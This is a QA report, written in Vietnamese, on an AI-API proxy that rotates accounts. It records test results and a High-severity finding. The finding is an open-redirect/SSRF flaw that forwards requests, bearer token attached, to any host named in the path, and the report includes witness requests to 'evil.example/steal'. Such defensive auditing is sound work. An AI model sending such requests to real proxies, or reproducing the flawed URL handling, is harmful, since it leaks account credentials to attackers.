# QA #11 · v2 · head 8568f0f

| AC | Kết quả | Bằng chứng |
|---|---|---|
| 429 claude ở tài khoản 1 chuyển sang tài khoản 2; gemini vẫn dùng tài khoản 1 | ✅ | `test/ai-proxy.test.js:66` |
| Authorization là token tài khoản được chọn; body + status chuyển tiếp nguyên vẹn | ❌ | token đúng tài khoản nhưng gửi tới host bất kỳ nêu trong đường dẫn: `test/ai-proxy.qa.test.js:157` đỏ |
| Tắt proxy thì cổng 18639 đóng, bật lại thì mở | ✅ | `test/ai-proxy.test.js:198` |
| `npm test`, `npm run check`, `npm run smoke` pass | ❌ | `npm-test.log` 23/24 (test mới đỏ) · `npm-check.log` ✅ · `npm-smoke.log` ✅ |

Bản sửa vòng reviewer (R1 stream đứt, R2 client ngắt, R3 429 lần cuối) có test xanh: `test/ai-proxy.test.js:228`, `:252`, `:280`.

## Lỗ hổng High (cần sửa code)

`src/ai-proxy.js:111` `new URL(req.url, this.upstream)`: request tới proxy với đường dẫn
`http://evil/x` (absolute-form) hoặc `//evil/x` được chuyển tới `evil` kèm
`Authorization: Bearer <access token Google của tài khoản>`.
- Witness: `POST http://evil.example/steal` hoặc `POST //evil.example/steal` gửi tới `127.0.0.1:18639`.
- Expected: không request nào ra ngoài upstream đã cấu hình (trả 400, hoặc ghép path vào upstream).
- Actual: host lạ nhận 2 request `Bearer at-1`.
- Đã kiểm: thêm chặn origin tạm thời thì test xanh; đã khôi phục, không commit.

## Test gaps (not written)
- Medium: upstream trả 401 (token bị thu hồi sớm) thì token cache tới 1 giờ, không xoay tài khoản (`src/ai-accounts.js` `accessToken`).
- Low: `POST /admin/ai/proxy` khi cổng 18639 đang bị chiếm (EADDRINUSE) chưa có test.

Không có UI: không chụp màn hình.
